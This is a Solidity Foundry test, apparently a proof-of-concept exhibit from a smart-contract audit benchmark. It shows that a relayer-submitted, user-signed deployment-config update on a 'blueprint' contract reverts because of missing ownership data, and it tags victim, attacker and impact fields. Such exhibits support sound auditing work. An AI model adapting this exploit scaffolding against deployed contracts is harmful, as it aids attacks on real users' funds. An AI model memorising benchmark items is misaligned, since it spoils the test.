// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L09_r1 is ExhibitHarness {
    function _setupPayment(address user) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAndPickup(address user, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function exploit() internal override {
        uint256 userPk = 0xB0B;
        address user = vm.addr(userPk);
        address relayer = address(0xCAFE);

        _victim(user);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment(user);

        bytes32 pid = keccak256("direct-project");
        string memory proposal = "proposal";
        string memory url = "http://example.com";
        bytes32 requestID = _createAndPickup(user, pid, proposal, url);

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(userPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken),
                pid,
                requestID,
                updatedConfig,
                sig
            )
        );
        assertFalse(ok, "WithSig update should revert due to missing deploymentOwners");
    }
}
